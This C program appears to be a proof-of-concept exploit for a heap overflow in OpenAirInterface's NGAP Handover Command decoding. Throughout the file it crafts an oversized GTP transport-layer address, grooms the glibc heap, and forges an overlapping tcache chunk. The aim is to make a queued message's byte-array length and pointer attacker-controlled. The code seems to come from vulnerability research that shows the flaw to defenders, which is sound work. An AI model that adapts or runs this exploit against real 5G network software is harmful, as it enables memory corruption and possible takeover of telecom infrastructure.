#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "common/utils/ds/byte_array.h"
#include "openair2/COMMON/ngap_messages_types.h"
#include "NGAP_GTPTunnel.h"
#include "NGAP_HandoverCommandTransfer.h"
#include "NGAP_TargetNGRANNode-ToSourceNGRANNode-TransparentContainer.h"
#include "NGAP_UPTransportLayerInformation.h"
#include "aper_decoder.h"
#include "aper_encoder.h"
#include "uper_decoder.h"
#include "uper_encoder.h"

enum {
  ADDRESS_BYTES = 92,
  OAI_MESSAGE_HEADER_BYTES = 40,
  OAI_ITTI_PADDING_BYTES = 32,
};

__attribute__((noinline))
static void oai_bitstring_to_tnl(transport_layer_addr_t *out,
                                 const BIT_STRING_t in)
{
  if (in.size) {
    memcpy(out->buffer, in.buf, in.size);
    out->length = in.size;
  }
}

__attribute__((noinline))
static void prime_dynamic_mmap_threshold(size_t size)
{
  volatile unsigned char *prime = calloc(1, size);
  prime[0] = 1;
  free((void *)prime);
}

static void *encode_empty_target_container(size_t *encoded_size)
{
  NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer_t source = {0};
  source.rRCContainer.buf = malloc(64);
  memset(source.rRCContainer.buf, 'R', 64);
  source.rRCContainer.size = 64;
  void *encoded = NULL;
  ssize_t size = aper_encode_to_new_buffer(
      &asn_DEF_NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer,
      NULL, &source, &encoded);
  if (size <= 0)
    return NULL;
  *encoded_size = size;
  return encoded;
}

int main(void)
{
  setvbuf(stdout, NULL, _IONBF, 0);

  size_t target_size = 0;
  void *target_encoded = encode_empty_target_container(&target_size);
  if (!target_encoded)
    return 1;

  size_t allocation_size = OAI_MESSAGE_HEADER_BYTES +
                           OAI_ITTI_PADDING_BYTES +
                           sizeof(ngap_handover_command_t);
  prime_dynamic_mmap_threshold(allocation_size);

  /*
   * Models attacker-influenced allocations made by the outer NGAP decoder.
   * This 0x60 chunk shifts the target pointers into one low-byte window.
   */
  volatile unsigned char *groom = calloc(1, 80);
  groom[0] = 1;

  unsigned char *allocation = calloc(1, allocation_size);
  ngap_handover_command_t *msg =
      (ngap_handover_command_t *)(allocation + OAI_MESSAGE_HEADER_BYTES);
  transport_layer_addr_t *destination =
      &msg->pdu_sessions[NR_MAX_NB_PDU_SESSIONS - 1]
           .ho_command_transfer.gNB_addr;

  unsigned char *copy_destination = destination->buffer;
  unsigned char *fake_user = (unsigned char *)&msg->handoverCommand;

  /*
   * Construct the exact address bytes sent on the wire. The sender calculates
   * the final pointer byte from its assumed knowledge of the process heap
   * address. Encoding into a caller buffer performs no intervening heap
   * allocation in this type's encoder.
   */
  unsigned char wire_address[ADDRESS_BYTES] = {0};
  wire_address[19] = 0x51;
  wire_address[83] = 0x41;
  wire_address[91] = (unsigned char)(uintptr_t)fake_user;
  unsigned char teid[4] = {0};
  NGAP_GTPTunnel_t source_gtp = {0};
  source_gtp.transportLayerAddress.buf = wire_address;
  source_gtp.transportLayerAddress.size = sizeof(wire_address);
  source_gtp.gTP_TEID.buf = teid;
  source_gtp.gTP_TEID.size = sizeof(teid);
  NGAP_UPTransportLayerInformation_t source_up = {
      .present = NGAP_UPTransportLayerInformation_PR_gTPTunnel,
  };
  source_up.choice.gTPTunnel = &source_gtp;
  NGAP_HandoverCommandTransfer_t source_transfer = {
      .dLForwardingUP_TNLInformation = &source_up,
  };
  unsigned char handover_encoded[512] = {0};
  asn_enc_rval_t encoded_rval =
      uper_encode_to_buffer(&asn_DEF_NGAP_HandoverCommandTransfer,
                            NULL, &source_transfer,
                            handover_encoded, sizeof(handover_encoded));
  if (encoded_rval.encoded <= 0)
    return 2;
  size_t handover_size = (encoded_rval.encoded + 7) / 8;

  NGAP_HandoverCommandTransfer_t *decoded = NULL;
  asn_dec_rval_t rval =
      uper_decode_complete(NULL, &asn_DEF_NGAP_HandoverCommandTransfer,
                           (void **)&decoded,
                           handover_encoded, handover_size);
  if (rval.code != RC_OK)
    return 1;

  NGAP_UPTransportLayerInformation_t *up =
      decoded->dLForwardingUP_TNLInformation;
  NGAP_GTPTunnel_t *gtp = up->choice.gTPTunnel;

  if (fake_user - copy_destination != 27 ||
      (unsigned char *)decoded - copy_destination != 91 ||
      ((uintptr_t)up & ~(uintptr_t)0xff) !=
          ((uintptr_t)fake_user & ~(uintptr_t)0xff)) {
    fprintf(stderr, "unexpected heap layout\n");
    return 3;
  }

  printf("message=%p handoverCommand=%p decoded=%p up=%p\n",
         allocation, fake_user, (void *)decoded, (void *)up);

  oai_bitstring_to_tnl(destination, gtp->transportLayerAddress);
  ASN_STRUCT_FREE(asn_DEF_NGAP_HandoverCommandTransfer, decoded);

  /*
   * This is the allocation performed by the mandatory transparent-container
   * decoder. sizeof(the decoded root) is 72, which maps to the forged 0x50
   * tcache chunk.
   */
  NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer_t *target = NULL;
  rval = aper_decode_complete(
      NULL,
      &asn_DEF_NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer,
      (void **)&target, target_encoded, target_size);
  if (rval.code != RC_OK) {
    fprintf(stderr, "empty target container was rejected\n");
    return 4;
  }
  printf("target root=%p target buffer=%p expected overlap=%p\n",
         (void *)target, target->rRCContainer.buf, fake_user);
  if (target->rRCContainer.buf != fake_user ||
      target->rRCContainer.size != 64)
    return 5;

  /*
   * Mirrors decode_ng_handover_command(): assignment followed by freeing the
   * decoded target container. This leaves both the real 0x50 target root and
   * the forged overlapping 0x50 RRC buffer in the NGAP thread's tcache while
   * the ITTI message itself remains live and could be queued to RRC.
   */
  msg->handoverCommand =
      create_byte_array(target->rRCContainer.size, target->rRCContainer.buf);
  ASN_STRUCT_FREE(
      asn_DEF_NGAP_TargetNGRANNode_ToSourceNGRANNode_TransparentContainer,
      target);

  unsigned char attacker_bytes[64];
  memset(attacker_bytes, 0x41, sizeof(attacker_bytes));
  uint64_t chosen_len = 0x1111111111111111ULL;
  uint64_t chosen_ptr = 0x2222222222222222ULL;
  memcpy(attacker_bytes, &chosen_len, sizeof(chosen_len));
  memcpy(attacker_bytes + 8, &chosen_ptr, sizeof(chosen_ptr));

  /*
   * Models a subsequent create_byte_array(64, network_bytes) in the NGAP
   * thread, such as the NAS-PDU copy in DownlinkNASTransport.
   */
  byte_array_t first = create_byte_array(sizeof(attacker_bytes),
                                         attacker_bytes);
  byte_array_t second = create_byte_array(sizeof(attacker_bytes),
                                          attacker_bytes);
  printf("first allocation=%p second allocation=%p expected overlap=%p\n",
         first.buf, second.buf, fake_user);
  printf("queued message len=%#zx buf=%p\n",
         msg->handoverCommand.len, msg->handoverCommand.buf);

  if (second.buf != fake_user ||
      msg->handoverCommand.len != chosen_len ||
      (uintptr_t)msg->handoverCommand.buf != chosen_ptr)
    return 6;

  puts("queued ITTI byte_array len and pointer are attacker-controlled");
  return 0;
}
